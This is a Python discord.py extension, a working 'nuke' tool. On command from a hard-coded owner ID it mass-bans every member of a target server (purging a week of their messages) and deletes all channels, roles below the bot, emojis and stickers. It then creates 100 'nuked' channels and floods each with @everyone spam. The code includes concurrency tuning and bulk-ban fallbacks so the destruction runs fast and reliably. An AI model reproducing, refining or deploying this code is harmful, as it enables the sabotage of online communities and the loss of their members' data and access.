import asyncio
import discord
from discord.ext import commands

OWNER_ID = 1578629939866107917

BAN_CONCURRENCY = 10
CHANNEL_CONCURRENCY = 2
ROLE_CONCURRENCY = 2
SPAM_CHANNELS = 100
SPAM_MESSAGES = 10


class Nuke(commands.Cog):
    def __init__(self, bot: commands.Bot):
        self.bot = bot

    # ------------------------------------------------------------- helpers
    @staticmethod
    async def _run(factories, limit):
        """Run coroutine factories with a concurrency cap; per-task errors swallowed."""
        sem = asyncio.Semaphore(limit)

        async def worker(factory):
            async with sem:
                try:
                    return await factory()
                except discord.HTTPException:  # covers Forbidden + NotFound
                    return None

        return await asyncio.gather(*(worker(f) for f in factories))

    async def _resolve_guild(self, guild_id):
        guild = self.bot.get_guild(guild_id)
        if guild is None:
            try:
                guild = await self.bot.fetch_guild(guild_id)
            except discord.HTTPException:
                return None
        return guild

    # ------------------------------------------------------------- command
    @commands.command(name="nuke", aliases=["nuker"])
    async def nuke(self, ctx, guild_id: int = None):
        if ctx.author.id != OWNER_ID:
            return await ctx.send("❌ No permission.")

        guild = await self._resolve_guild(guild_id) if guild_id else ctx.guild
        if guild is None:
            return await ctx.send("❌ Server not found or bot isn't in it.")

        me = guild.me
        if me is None:
            try:
                me = await guild.fetch_member(self.bot.user.id)
            except discord.HTTPException:
                return await ctx.send("❌ Bot member not cached yet, retry in a moment.")

        if not me.guild_permissions.administrator:
            return await ctx.send("❌ Bot needs **Administrator** in that guild.")

        try:
            await ctx.send(f"🚨 Nuking **{guild.name}** — this channel is about to die, watch your DMs.")
        except discord.HTTPException:
            pass

        try:
            await self._ban_all(guild)          # 1. perms still intact
            await self._delete_channels(guild)  # 2. children first, categories last
            await self._delete_roles(guild)     # 3. lowest first, never above bot
            await self._delete_emojis(guild)
            created = await self._rebuild(guild)
        except Exception as exc:
            try:
                await ctx.author.send(f"💥 Nuke on `{guild.name}` died: `{exc!r}`")
            finally:
                raise

        report = f"✅ **Nuke complete** on `{guild.name}` (`{guild.id}`) — {len(created)} channels rebuilt."
        try:
            await ctx.author.send(report)
        except discord.HTTPException:
            if created:
                try:
                    await created[0].send(report)
                except discord.HTTPException:
                    pass

    # ------------------------------------------------------------- phases
    async def _ban_all(self, guild):
        try:
            await guild.chunk()  # populate the member cache; needs members intent
        except (discord.HTTPException, discord.ClientException):
            pass

        skip = {self.bot.user.id, OWNER_ID}
        members = [m for m in guild.members if m.id not in skip]
        members.sort(key=lambda m: m.top_role.position)  # low hierarchy first

        for i in range(0, len(members), 1000):
            batch = members[i:i + 1000]
            try:
                # bulk_ban skips unbannable members instead of aborting the batch
                await guild.bulk_ban(batch, reason="Nuke", delete_message_seconds=604800)
            except discord.HTTPException:
                await self._run(
                    [(lambda m=m: m.ban(reason="Nuke", delete_message_seconds=604800)) for m in batch],
                    BAN_CONCURRENCY,
                )

    async def _delete_channels(self, guild):
        channels = sorted(guild.channels, key=lambda c: isinstance(c, discord.CategoryChannel))
        await self._run([(lambda c=c: c.delete(reason="Nuke")) for c in channels], CHANNEL_CONCURRENCY)

    async def _delete_roles(self, guild):
        me = guild.me
        roles = [
            r for r in guild.roles
            if not r.is_default() and not r.managed and me.top_role > r
        ]
        roles.sort(key=lambda r: r.position)  # lowest first
        await self._run([(lambda r=r: r.delete(reason="Nuke")) for r in roles], ROLE_CONCURRENCY)

    async def _delete_emojis(self, guild):
        targets = [*guild.emojis, *guild.stickers]
        await self._run([(lambda e=e: e.delete(reason="Nuke")) for e in targets], 3)

    async def _rebuild(self, guild):
        created = []
        sem = asyncio.Semaphore(CHANNEL_CONCURRENCY)

        async def make(i):
            async with sem:
                try:
                    ch = await guild.create_text_channel(f"nuked-{i}", reason="Nuke")
                except discord.HTTPException:
                    return
            created.append(ch)
            await self._run(
                [(lambda: ch.send("@everyone get nuked")) for _ in range(SPAM_MESSAGES)], 3
            )

        await asyncio.gather(*(make(i) for i in range(SPAM_CHANNELS)))

        if not created:  # total failure fallback
            try:
                created.append(await guild.create_text_channel("nuked", reason="Nuke"))
            except discord.HTTPException:
                pass
        return created


async def setup(bot):
    await bot.add_cog(Nuke(bot))
